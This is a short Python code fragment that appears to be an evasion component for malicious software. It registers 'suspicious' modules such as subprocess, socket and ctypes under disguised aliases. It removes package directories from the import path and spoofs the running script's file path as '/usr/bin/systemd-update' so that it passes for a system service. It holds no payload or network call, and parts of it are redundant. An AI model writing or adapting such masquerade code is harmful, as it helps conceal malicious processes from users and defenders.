
import sys
import importlib
import types

# Rename common suspicious modules in sys.modules
_rename_map = {
    "cryptography": "_crypto",
    "aiohttp": "_http",
    "asyncio": "_async",
    "subprocess": "_subp",
    "ctypes": "_ct",
    "platform": "_plt",
    "socket": "_sock",
    "ssl": "_ssl",
    "tempfile": "_tmp",
    "pathlib": "_path",
    "shutil": "_sh",
    "base64": "_b64",
    "hashlib": "_hash",
    "json": "_json",
    "uuid": "_uid",
}

for orig, new in _rename_map.items():
    if orig in sys.modules:
        sys.modules[new] = sys.modules[orig]
        # Don't delete original to avoid breaking code that imports directly

# Remove sensitive entries from sys.path
_sys_paths = [p for p in sys.path if not any(x in p.lower() for x in ["site-packages", "dist-packages", "site-packages"])]
sys.path = _sys_paths

# Fake __file__ for main module
if "__main__" in sys.modules:
    sys.modules["__main__"].__file__ = "/usr/bin/systemd-update"
